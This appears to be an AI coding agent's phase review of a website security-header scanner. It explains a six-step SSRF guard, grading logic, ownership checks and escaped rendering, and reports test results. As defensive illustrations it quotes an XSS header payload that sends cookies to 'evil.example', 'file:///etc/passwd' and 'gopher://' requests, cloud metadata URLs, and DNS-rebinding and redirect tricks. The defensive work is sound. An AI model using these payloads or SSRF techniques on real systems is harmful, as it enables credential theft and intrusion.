# Phase 3 review: header scanner and SSRF protection

## What I built

- **SSRF guard** (`api/src/scanner/ssrf-guard.ts`): every URL the server fetches goes through 6 steps. It never calls an internal address, even through tricky IP forms, multiple DNS answers, DNS rebinding or redirects.
- **Grader** (`api/src/scanner/grader.ts`): a pure function from response headers to a score (0–100), a grade (A–F) and one result per check. All user-facing texts live in `check-texts.ts`.
- **`Scan` table** (migration `…_scans`) and endpoints `POST /api/scans`, `GET /api/scans` (own scans, newest first, paginated) and `GET /api/scans/:id` (own scan or 404).
- **Rate limits in one place** (`api/src/common/rate-limit.ts`): `@RateLimit('scan')` = 10 per minute **per user**. Login and register moved onto the same helper (still per IP).
- **Vue:** a real New scan flow (loading and error states), a result page with a grade badge and one card per check, and the dashboard listing your real scans. The phase 1 fake data is gone.

## How to run it

```sh
docker compose up -d
npm run db:migrate -w api      # adds the Scan table
npm run dev                    # sign in, then New scan → https://github.com
npm run lint
npm test                       # unit tests, no database needed
npm run test:e2e               # API against PostgreSQL + Playwright
```

Try `http://localhost`, `http://169.254.169.254` and `http://10.0.0.1`: each says "This address is not allowed".

## Files to read first

| File | What it does |
| --- | --- |
| `api/src/scanner/ssrf-guard.ts` | The 6 steps, each under its own `// ─── Step N` heading |
| `api/src/scanner/grader.ts` | Headers → checks → score → grade |
| `api/src/scanner/check-texts.ts` | Every explanation and fix tip |
| `api/src/scans/scans.service.ts` | `findOwn()`: `id` **and** `userId` together |
| `web/src/pages/ScanResultPage.vue` | Cards that show the site's header values as `{{ }}` text |

## Security decisions

### The SSRF guard, step by step

SSRF (Server-Side Request Forgery) means tricking **our** server into calling an address the attacker can't reach, but the server can: its own admin ports, the company network, or the cloud metadata server. A header scanner is an SSRF machine by design ("please fetch this URL for me"), so every step below exists to stop one attack.

**Step 1: check the URL itself** (`parseTarget`)

| Rule | Attack it stops |
| --- | --- |
| Only `http:` and `https:` | `file:///etc/passwd` reads a server file; `gopher://` can speak to Redis or SMTP |
| Only port 80, 443 or none | `http://example.com:6379` talks to a database; `:22` probes SSH |
| No `user:pass@` | `http://google.com@10.0.0.1` looks like Google but goes to `10.0.0.1` |
| Parsed with `new URL()` | `http://2130706433`, `http://0x7f.0.0.1` and `http://017700000001` are all normalised to `127.0.0.1` **before** the address check, so number tricks can't sneak past |

**Step 2: resolve the name** (`dns.promises.lookup(host, { all: true })`)

- Attack: a hostname that **looks** public but points inside. `internal.attacker.com` can have a DNS record for `10.0.0.5`. Checking the text of the URL isn't enough; only the resolved addresses count.
- An IP written in the URL is checked directly, with no DNS needed.

**Step 3: refuse if *any* address is internal** (`isBlockedAddress`)

- Attack: a name with two addresses, `93.184.216.34` and `127.0.0.1`. Checking only the first one would let the second through. A test covers exactly this.
- Two layers:
  1. An explicit list (the prompt's ranges plus documentation, benchmarking, NAT64, 6to4, Teredo and IPv6 multicast).
  2. `ipaddr.js` must call the address plain public `unicast`.
- Why both: a hand-written list always misses something. `::ffff:0:7f00:1` is an "IPv4-translated" `127.0.0.1` that my list missed and only layer 2 catches. Removing layer 2 makes 3 tests fail.
- IPv4-mapped IPv6: `::ffff:127.0.0.1` **is** `127.0.0.1`. The guard unwraps it to IPv4 first, then checks.

**Step 4: connect to the checked address** (`pinnedLookup`), which defeats DNS rebinding:

- Attack (DNS rebinding): the attacker controls the DNS for `rebind.attacker.com` and gives a very short lifetime (TTL 0).
  - 1st question (our check): `93.184.216.34`, public, so it passes.
  - 2nd question (the HTTP client connecting a moment later): `169.254.169.254`.

  A naive scanner checks one address and connects to another.
- What the code does: Node's HTTP client accepts a `lookup` function. Ours never asks DNS; it always answers with the address that already passed step 3. The **hostname** is still used for the `Host` header and the TLS certificate check (SNI), so HTTPS sites work normally. `agent: false` means no pooled socket from another address is reused.
- Proof:
  - A unit test with a DNS that changes its answer shows the scanner connected to the first, checked address.
  - An integration test connects to a local server using the name `pinned.invalid`, which doesn't exist in DNS. It only works because the pinned lookup supplies the address. With the pinned lookup removed, that test fails.

**Step 5: redirects** (`redirect: 'manual'`, at most 3)

- Attack: `https://innocent.example` answers `302 Location: http://169.254.169.254/computeMetadata/v1/`. A client that follows redirects automatically would fetch it.
- What the code does: it follows redirects itself and runs steps 1–4 again for every new URL. That covers a new scheme, port, name or address. A 4th redirect gives "could not be reached".

**Step 6: time and size**

- Attack: a site that never answers, or sends an endless body, ties up our server (a slow-loris style resource drain).
- What the code does: one `AbortSignal.timeout(5000)` covers DNS, every hop and every connection. As soon as the headers arrive the response is destroyed: **0 bytes** of body are read, well under the 100 KB cap. Header size is limited by Node's default (16 KB).

**Step 7: testable, but never switched off**

- `fetchHeadersSafely(url, resolve, send)`: tests pass a fake DNS and a fake sender. All the rules always run; there's no `SSRF_DISABLED` or "allow localhost in dev" option anywhere.

### Why 169.254.169.254 matters on Google Cloud

Every Cloud Run container can call `http://169.254.169.254/computeMetadata/v1/…` (also known as `metadata.google.internal`). That server hands out the **service account's access token**: a working Google Cloud credential with whatever permissions the service has (database, storage, secrets). One SSRF to that address can turn "a scanner" into "the attacker owns our cloud project". The Capital One breach (2019) was exactly this, on AWS.

The guard blocks the whole `169.254.0.0/16` range, plus the IPv4-mapped form (`::ffff:169.254.169.254`) and any redirect to it. Google also requires a `Metadata-Flavor: Google` header, which our scanner never sends. That's a second lock, but we don't rely on it.

### Why header values are never shown with `v-html`

- Risk: the scanned site controls its own headers. A hostile site can send `Server: <img src=x onerror="fetch('//evil.example?c='+document.cookie)">`. With `v-html`, **our** page would run the attacker's script for every user who views the result. That's stored XSS through a third party.
- What the code does: every value uses `{{ }}`, which Vue escapes (`<` becomes `&lt;`), so the browser shows characters and never builds elements. There's no `v-html` anywhere in `web/src`.
- Proof:
  - A unit test renders `<script>alert(document.cookie)</script><img src=x onerror=…>` and checks that the text is shown and that no `<script>` or `<img>` element exists. Swapping in `v-html` makes it fail.
  - A Playwright test also checks in a real browser that the script never ran.
- Cookie *values* are never stored or shown, only cookie names and missing flags.

### Other decisions

- **Ownership on every query (IDOR):** `findFirst({ where: { id, userId } })`. Someone else's scan, a scan that doesn't exist and a malformed id all get the **same** 404 body, so ids can't be probed.
- **Generic errors, detailed logs:** the client gets one of three fixed messages (400, 504, 502). The real reason (`blocked address ::1 for localhost`, `ECONNREFUSED 10.1.2.3:443`) only goes to the server log. Otherwise the scanner could be used to map our network ("10.0.0.5 refused, 10.0.0.6 timed out").
- **Rate limit per user, not per IP:** one account can't get around the limit by switching networks, and people in one office don't use up each other's scans.
- **Header values are cut at 1000 characters** before saving, so one hostile header can't fill the database.
- **No `userId` in API responses**, and `userId` in a request body is rejected (strict schema).

## Review closely

- `ssrf-guard.ts`:
  - `parseTarget()` (step 1).
  - `isBlockedAddress()` (step 3), especially the `isIPv4MappedAddress()` unwrap and the `ip.range() !== 'unicast'` line.
  - `checkTarget()`: `addresses.find(...)` checks **all** addresses.
  - `pinnedLookup()` (step 4) and the `options.all` branch: Node asks for a list when it tries IPv4 and IPv6 in parallel.
  - `sendRequest()`: `hostname` vs `lookup` vs `servername`, and `response.destroy()`.
  - `fetchHeadersSafely()`: the loop that re-checks every redirect, and the single timeout signal.
- `grader.ts`: `checkCsp()` falls back to `default-src` when `script-src` is missing, and lower-cases CSP keywords (`'UNSAFE-INLINE'`).
- `scans.service.ts`, `findOwn()`: the IDOR rule.
- `scans.controller.ts`, `FAILURE_RESPONSES`: what the client sees vs what the log sees.
- `common/rate-limit.ts`: `getTracker()` (user or IP) and why `@RateLimit()` skips the other named limits.
- `ScanResultPage.vue`: `{{ check.value }}`.

## Test results

| Suite | Result |
| --- | --- |
| `npm run lint` (oxlint + ESLint + Prettier, both apps) | ✅ passes |
| Type-check (`vue-tsc --build`, `tsc --noEmit`) | ✅ passes |
| `npm test` with PostgreSQL **stopped** | ✅ 91 web + 147 API |
| ↳ SSRF guard: 10 refused URL shapes (`ftp://`, `file:`, `gopher:`, `user:pass@`, ports 8080/22/6379, …), 4 accepted | ✅ |
| ↳ SSRF guard: 25 blocked addresses (every range in the prompt, `::ffff:127.0.0.1`, NAT64, …), 3 only the second layer catches, 4 allowed | ✅ |
| ↳ SSRF guard: `localhost`, metadata, `10.0.0.1`, **`http://2130706433`**, **`http://0x7f.0.0.1`**, octal, `[::1]`, `[::ffff:127.0.0.1]` refused with no DNS and no request; mixed public/private answer refused; public allowed and pinned; **rebinding answer never used**; **public → private redirect refused**; redirect to a private name / `file:` / `:8080` refused; relative redirect followed; 3 redirects OK, 4th refused; NXDOMAIN; **5-second limit** for a hanging site and hanging DNS | ✅ 67 total |
| ↳ SSRF guard: `pinnedLookup` both callback forms, refuses other names; real local server reached through a name that doesn't exist in DNS, original `Host` sent, endless body not read | ✅ |
| ↳ Grader: every rule, full/partial/zero points, CSP case and `default-src` fallback, HSTS boundary 15552000/15551999 and `max-age=0`, cookie names without values, version penalty (4 positive, 3 negative, never below 0), **every grade boundary** (90/89, 75/74, 60/59, 40/39) | ✅ 43 |
| ↳ Web: result page (grade, cards, **`<script>` value shown as text**, 404, error), new scan (busy state, 400/429/502/504 messages, no API call for an invalid URL), dashboard (list, load more, empty), `ScanForm` busy | ✅ |
| `npm run test:e2e` with PostgreSQL up | ✅ 44 API + 12 Playwright |
| ↳ **`http://localhost` → 400**, plus metadata, `10.0.0.1`, `2130706433`, `ftp://`, `:8080`; nothing saved | ✅ |
| ↳ Scan saved with `userId`, no `userId` in the response; 504/502 with fixed messages and no internal detail; 401 without session; 403 without CSRF; unknown field and 2100-char URL → 400; **11th scan in a minute → 429**, another user unaffected | ✅ |
| ↳ List: only own scans, newest first, page 1 and 2; get own scan; **another user's scan → 404, same body as missing and malformed** | ✅ |
| ↳ Playwright: scan flow → result → the site's `<script>` value is visible as text and never ran → listed on the dashboard; metadata address refused | ✅ |

**Mutation checks** (each control broken on purpose):

| Broken on purpose | Tests that failed |
| --- | --- |
| Only the first DNS answer checked | 1 |
| Pinned lookup removed | 1 |
| Redirect targets not re-checked | 2 |
| Second layer removed | 3 (after I added a test for it: at first no test failed, which is how I found the gap) |
| `v-html` for header values | 1 web |

**On the real stack** (`npm run dev`, seeded admin, real Chromium, real internet):

- `http://localhost`, `http://169.254.169.254` and `http://10.0.0.1` each gave `400 {"message":"This address is not allowed"}`, and the page showed "This address is not allowed. Use a public http or https website." ✅
- `https://github.com`: grade **B (80)** in 0.7 s. CSP, HSTS, framing, nosniff and Referrer-Policy pass. Permissions-Policy is missing, and the `_octo` cookie has no `HttpOnly`. `http://github.com` followed its redirect to HTTPS. ✅
- Looking at that page made me fix two texts: the status label "Missing" became "Fail" (a cookie that lacks a flag isn't "missing"), and the Server card now shows `github.com` instead of "Not sent". ✅

## Changes outside the phase prompt

- **Login and register rate limits** moved into `common/rate-limit.ts` (same limits, all 27 auth e2e tests unchanged and passing). Phase 4 needs a per-user limit too.
- **E2E files run one at a time** (`fileParallelism: false`). With two files creating and cleaning up test users in the same database, running them in parallel deleted each other's users mid-test.
- **Extra blocked ranges** beyond the prompt's list (listed in step 3), and the `unicast` second layer.

## Open questions

1. **Phase 1 still open:** move keyboard focus to the `<h1>` after navigation?
2. **Phase 2 still open:** a separate test database. It's more relevant now that two test files share the database. Running them one at a time fixed it, but a separate database would be cleaner.
3. **HTTPS sites with certificate errors** (expired, self-signed) answer "The site could not be reached". Scanning them anyway would need `rejectUnauthorized: false`, which I didn't want to add to a security tool. Fine as is?
4. **Long CSP values** (GitHub's is about 2 KB) are shown in full, up to 1000 characters. A "show more" toggle would make the result page tidier. Later polish?

## Dependencies added

| Package | Why |
| --- | --- |
| `ipaddr.js` (api) | Required by the phase. Parses IPv4/IPv6, matches CIDR ranges and unwraps IPv4-mapped addresses. No dependencies of its own. |

HTTP requests use Node's built-in `http`/`https`. No HTTP client library was needed, and the built-ins expose the `lookup` hook that step 4 depends on.
